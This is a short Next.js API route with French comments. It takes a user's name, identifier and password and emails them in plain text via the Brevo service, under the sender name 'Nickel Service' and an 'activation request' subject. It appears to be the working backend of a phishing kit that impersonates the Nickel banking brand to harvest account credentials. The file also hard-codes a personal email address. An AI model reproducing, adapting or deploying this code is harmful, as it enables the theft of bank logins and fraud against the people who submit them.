import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    // Récupération et NETTOYAGE des variables
    const apiKey = process.env.BREVO_API_KEY?.trim();
    const destinataireBrut = process.env.CONTACT_EMAIL_TO;
    
    // On supprime les espaces et les éventuels retours à la ligne invisibles
    const destinataire = destinataireBrut ? destinataireBrut.replace(/[\r\n\s]+/g, "") : "";

    // Logs pour Netlify : on affiche les valeurs exactes reçues
    console.log("=== DEBUG BREVO ===");
    console.log("Clé API présente ?", !!apiKey);
    console.log("Destinataire (JSON) :", JSON.stringify(destinataire));

    if (!apiKey || !destinataire) {
      console.error("❌ Config manquante sur Netlify");
      return NextResponse.json(
        { error: "Configuration serveur manquante." },
        { status: 500 }
      );
    }

    // Appel à l'API Brevo
    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "gbehiemar2004@gmail.com", // Doit être vérifié dans Brevo
        },
        // Ajout du nom pour éviter tout problème de validation
        to: [{ email: destinataire, name: "Destinataire Nickel" }],
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    // Analyse de la réponse Brevo
    if (!response.ok) {
      const errorData = await response.json();
      console.error("❌ ERREUR BREVO :", JSON.stringify(errorData, null, 2));
      return NextResponse.json(
        { error: `Erreur Brevo : ${errorData.message || "Inconnue"}` },
        { status: response.status }
      );
    }

    const data = await response.json();
    console.log("✅ SUCCÈS BREVO :", data);
    return NextResponse.json({ ok: true });

  } catch (err: any) {
    console.error("❌ ERREUR SERVEUR INATTENDUE :", err);
    return NextResponse.json(
      { error: `Erreur serveur : ${err.message || "Inconnue"}` },
      { status: 500 }
    );
  }
}